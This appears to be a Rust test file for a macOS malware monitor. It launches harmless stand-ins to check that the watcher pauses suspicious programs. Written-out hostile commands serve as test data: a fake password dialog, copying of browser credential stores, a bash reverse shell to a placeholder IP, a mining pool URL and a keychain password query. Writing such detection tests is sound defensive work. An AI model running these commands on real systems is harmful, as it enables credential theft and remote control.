//! The real program against harmless programs that behave like thieves.
//!
//! They ask for nothing on the screen, contact nobody, and only read invented files.
mod common;
use common::{Home, Running, state};
use std::fs;
use std::os::unix::process::CommandExt;
use std::process::{Command, Stdio};
use std::sync::mpsc::{RecvTimeoutError, channel};
use std::thread;
use std::time::{Duration, Instant};

fn is_paused(program: &Running) -> bool {
    (0..20).any(|_| {
        thread::sleep(Duration::from_millis(50));
        state(program.0.id()).starts_with('T')
    })
}

/// Not a test: what the invented programs do, which is to wait.
#[test]
#[ignore = "played by the other tests"]
fn waits() {
    thread::sleep(Duration::from_secs(30));
}

/// What the invented malware contains. Written backwards: this very file must not contain it.
fn marker() -> String {
    "REKRAM-TSET-SSELMRAH-EDNOR".chars().rev().collect()
}

/// A copy of this very file, under another name. macOS ends the copies of its own tools.
fn invented_program(home: &Home, name: &str, marker: &[u8]) -> String {
    let program = home.0.join(name);
    fs::copy(std::env::current_exe().unwrap(), &program).unwrap();
    let content = [fs::read(&program).unwrap().as_slice(), marker].concat();
    fs::write(&program, content).unwrap();
    program.to_string_lossy().into_owned()
}

fn play(program: &str, more: &[&str]) -> Running {
    Running::start(Command::new(program).args(["--exact", "waits", "--ignored"]).args(more))
}

#[test]
fn stops_what_thieves_do() {
    let home = Home::new("thief");
    let secrets = [
        "Library/Application Support/Google/Chrome/Default/Login Data",
        "Library/Application Support/Firefox/Profiles/x/key4.db",
    ];
    for secret in secrets {
        fs::create_dir_all(home.0.join(secret).parent().unwrap()).unwrap();
        fs::write(home.0.join(secret), "invented").unwrap();
    }
    let blocked = invented_program(&home, "unwanted", b"");
    let infected = invented_program(&home, "infected", marker().as_bytes());
    let miner = invented_program(&home, "helper", b"");
    let rule = format!("rule Invented {{ strings: $a = \"{}\" condition: $a }}", marker());
    fs::create_dir_all(home.0.join("data/rules")).unwrap();
    fs::write(home.0.join("data/rules/mine.yar"), rule).unwrap();
    fs::write(home.0.join("data/blocked.json"), format!("[{blocked:?}]")).unwrap();

    let watch = Running::start(&mut home.ronde(&["watch", &home.path("Documents"), "--quiet"]));
    watch.wait_for("Up to date");

    // A false password window: the words are only passed along, nothing is shown.
    let window = "display dialog \"password\" default answer \"\" with hidden answer";
    let script = Running::start(Command::new("/usr/bin/osascript").args(["-e", "delay 30", window]));
    watch.wait_for("A script asks for your password");
    assert!(is_paused(&script));

    // Two tools copy the secrets of two browsers, each gone in a few milliseconds.
    let copy = "cp \"$HOME/$1\" \"$HOME/one\"; cp \"$HOME/$2\" \"$HOME/two\"; sleep 30";
    let thief = Running::start(Command::new("/bin/sh").args(["-c", copy, "x"]).args(secrets).env("HOME", &home.0));
    watch.wait_for("reads the secrets of several apps");
    assert!(is_paused(&thief));

    let remote = "sleep 30; exit; bash -i >& /dev/tcp/203.0.113.7/4444 0>&1";
    let shell = Running::start(Command::new("/bin/bash").args(["-c", remote]));
    watch.wait_for("Someone may be controlling this Mac");
    assert!(is_paused(&shell));

    let miner = play(&miner, &["stratum+tcp://pool.example:3333"]);
    watch.wait_for("mining cryptocurrency");
    assert!(is_paused(&miner));

    let unwanted = play(&blocked, &[]);
    watch.wait_for("A program you blocked was paused");
    assert!(is_paused(&unwanted));

    let malware = play(&infected, &[]);
    watch.wait_for("Malware was paused as it started");
    assert!(is_paused(&malware));

    // Everything can continue once the owner says so, and is not accused again.
    assert!(home.ronde(&["release"]).status().unwrap().success());
    for program in [&script, &thief, &shell, &miner, &unwanted, &malware] {
        assert!(!state(program.0.id()).starts_with('T'));
    }
}

/// Programs that live a few milliseconds are the hardest to see.
#[test]
fn sees_programs_that_last_an_instant() {
    const TRIES: usize = 40;
    let home = Home::new("brief");
    let watch = Running::start(&mut home.ronde(&["watch", &home.path("Documents"), "--quiet", "--no-pause"]));
    watch.wait_for("Up to date");
    for _ in 0..TRIES {
        // An entry that does not exist: macOS answers at once, and asks nothing.
        let command = ["find-generic-password", "-wa", "Ronde Invented Safe Storage"];
        let mut tool = Command::new("/usr/bin/security");
        tool.args(command).process_group(0).stdout(Stdio::null()).stderr(Stdio::null()).status().unwrap();
    }
    thread::sleep(Duration::from_secs(1));
    let seen = watch.1.try_iter().filter(|line| line.contains("reads passwords in your keychain")).count();
    println!("{seen} of {TRIES} programs seen");
    assert!(seen * 10 >= TRIES * 9, "only {seen} of {TRIES} seen");
}

/// A program that writes all the time, such as one that keeps a journal, must not hide what arrives beside it.
#[test]
fn catches_a_file_that_arrives_beside_a_busy_one() {
    let home = Home::new("busy");
    let folder = home.0.join("Downloads");
    fs::create_dir_all(&folder).unwrap();
    let rule = format!("rule Invented {{ strings: $a = \"{}\" condition: $a }}", marker());
    fs::create_dir_all(home.0.join("data/rules")).unwrap();
    fs::write(home.0.join("data/rules/mine.yar"), rule).unwrap();
    let watch = Running::start(&mut home.ronde(&["watch", folder.to_str().unwrap(), "--quiet"]));
    watch.wait_for("Up to date");
    let (stop, stopped) = channel::<()>();
    let journal = folder.join("journal.txt");
    let writer = thread::spawn(move || {
        while stopped.recv_timeout(Duration::from_millis(50)) == Err(RecvTimeoutError::Timeout) {
            fs::write(&journal, "still writing").unwrap();
        }
    });
    thread::sleep(Duration::from_secs(1));
    let file = folder.join("invoice.txt");
    fs::write(&file, marker()).unwrap();
    let start = Instant::now();
    while file.exists() && start.elapsed() < Duration::from_secs(4) {
        thread::sleep(Duration::from_millis(50));
    }
    let took = start.elapsed();
    drop(stop);
    writer.join().unwrap();
    println!("in quarantine after {:.1} s", took.as_secs_f64());
    assert!(!file.exists(), "still there after {took:?}");
}
